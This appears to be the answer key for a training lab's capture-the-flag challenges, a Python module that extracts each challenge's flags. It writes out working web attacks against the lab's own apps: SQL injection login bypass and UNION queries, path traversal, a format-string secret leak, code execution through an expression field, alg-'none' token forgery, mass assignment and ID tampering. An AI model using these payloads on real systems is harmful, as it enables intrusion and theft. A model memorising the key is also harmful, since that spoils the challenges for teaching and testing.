"""Solutions for every challenge, using only what a player has.

Each function returns text that contains the flags, by objective. Objectives without a
flag are left out: the function brings the lab into the state that they ask for.
"""

import base64
import html
import json
from collections.abc import Callable
from urllib.parse import quote, urlencode

from client import Lab

Solution = Callable[[Lab], dict[str, str]]


def welcome(lab: Lab) -> dict[str, str]:
    _, headers, page = lab.request("/")
    hidden = lab.request("/robots.txt")[2].split("Disallow: ")[1].strip()
    return {
        "page-source": page,
        "response-header": headers["x-welcome"],
        "hidden-page": lab.request(hidden)[2],
    }


def linux_filesystem(lab: Lab) -> dict[str, str]:
    flags = {
        "hidden-file": lab.run("cat $(find /srv/reports -name '.*' -type f)"),
        "file-owner": lab.run("cat $(find /srv/shared -user marta)"),
        "locked-file": lab.run("chmod u+r letters/locked.txt && cat letters/locked.txt"),
        "closed-directory": lab.run(
            "cat $(grep -o '/srv/vault/[a-z0-9.-]*txt' /srv/reports/*.txt)"
        ),
    }
    lab.run("chmod 600 letters/locked.txt")  # The bonus objective.
    return flags


def http_basics(lab: Lab) -> dict[str, str]:
    status, headers, _ = lab.request("/news")
    assert status == 302 and headers["location"] == "/news/latest.html"
    status, door, _ = lab.request("/door")
    assert status == 405
    assert lab.request("/lounge")[0] == 403
    assert "HACKIN{" not in lab.request("/members", headers={"Cookie": "membership=guest"})[2]
    return {
        "redirect": headers["x-editor-note"],
        "method": lab.request("/door", door["allow"])[2],
        "referer": lab.request("/lounge", headers={"Referer": "http://partner.example/"})[2],
        "cookie": lab.request("/members", headers={"Cookie": "membership=gold"})[2],
    }


def sql_injection(lab: Lab) -> dict[str, str]:
    def sign_in(name: str) -> str:
        form = {"Content-Type": "application/x-www-form-urlencoded"}
        body = urlencode({"name": name, "password": "x"})
        return lab.request("/login.php", "POST", form, body)[2]

    def search(text: str) -> str:
        return lab.request(f"/?search={quote(text)}")[2]

    assert "Wrong name or password" in sign_in("admin")
    assert "Teapot" in search("tea") and "HACKIN{" not in search("")
    assert "Database error" in search("'")
    tables = search("' UNION SELECT table_name, 1 FROM information_schema.tables -- ")
    assert "staff_notes" in tables
    # The shop's account cannot read files.
    assert "root:" not in search("' UNION SELECT LOAD_FILE('/etc/passwd'), 1 -- ")
    return {
        "login-bypass": sign_in("admin' -- "),
        "hidden-product": search("' OR 1=1 -- "),
        "other-table": search("' UNION SELECT note, 1 FROM staff_notes -- "),
    }


def python_input(lab: Lab) -> dict[str, str]:
    def ask(path: str, value: str) -> str:
        return html.unescape(lab.request(f"{path}={quote(value)}")[2])

    assert "/app/private/backup.txt" in ask("/notes?name", "todo.txt")
    assert "HACKIN{" not in ask("/notes?name", "../private/backup.txt")
    # The other flags must not be readable with the notes reader.
    assert "only .txt" in ask("/notes?name", "....//settings.json")
    assert "42" in ask("/calculator?expression", "6 * 7")
    leak = "{user.__init__.__globals__[SETTINGS][SIGNING_KEY]}"
    return {
        "path-traversal": ask("/notes?name", "....//private/backup.txt"),
        "format-string": ask("/greeting?template", leak),
        "code-execution": ask("/calculator?expression", "open('/app/vault/flag').read()"),
    }


def node_api(lab: Lab) -> dict[str, str]:
    def call(method: str, path: str, token: str = "", body: object = None) -> tuple[int, str]:
        headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
        data = json.dumps(body) if body is not None else None
        status, _, text = lab.request(f"/api{path}", method, headers, data)
        return status, text

    def encode(value: object) -> str:
        return base64.urlsafe_b64encode(json.dumps(value).encode()).decode().rstrip("=")

    login = call("POST", "/login", body={"name": "player", "password": "parcel-party"})[1]
    token = json.loads(login)["token"]
    header, _, signature = token.split(".")
    assert call("GET", "/me")[0] == 401
    assert call("GET", "/me", f"{header}.{encode({'sub': 7})}.{signature}")[0] == 401
    assert call("GET", "/admin/report", token)[0] == 403
    [own_order] = json.loads(call("GET", "/orders", token)[1])

    call("PATCH", "/me", token, {"role": "admin"})
    forged = f"{encode({'alg': 'none'})}.{encode({'sub': own_order['handledBy']})}."
    return {
        "object-access": call("GET", f"/orders/{own_order['id'] - 2}", token)[1],
        "mass-assignment": call("GET", "/admin/report", token)[1],
        "forged-token": call("GET", "/inbox", forged)[1],
    }


SOLUTIONS: dict[str, Solution] = {
    "beginner-welcome-001": welcome,
    "beginner-linux-filesystem-001": linux_filesystem,
    "beginner-http-basics-001": http_basics,
    "beginner-sql-injection-001": sql_injection,
    "intermediate-python-input-001": python_input,
    "intermediate-node-api-001": node_api,
}
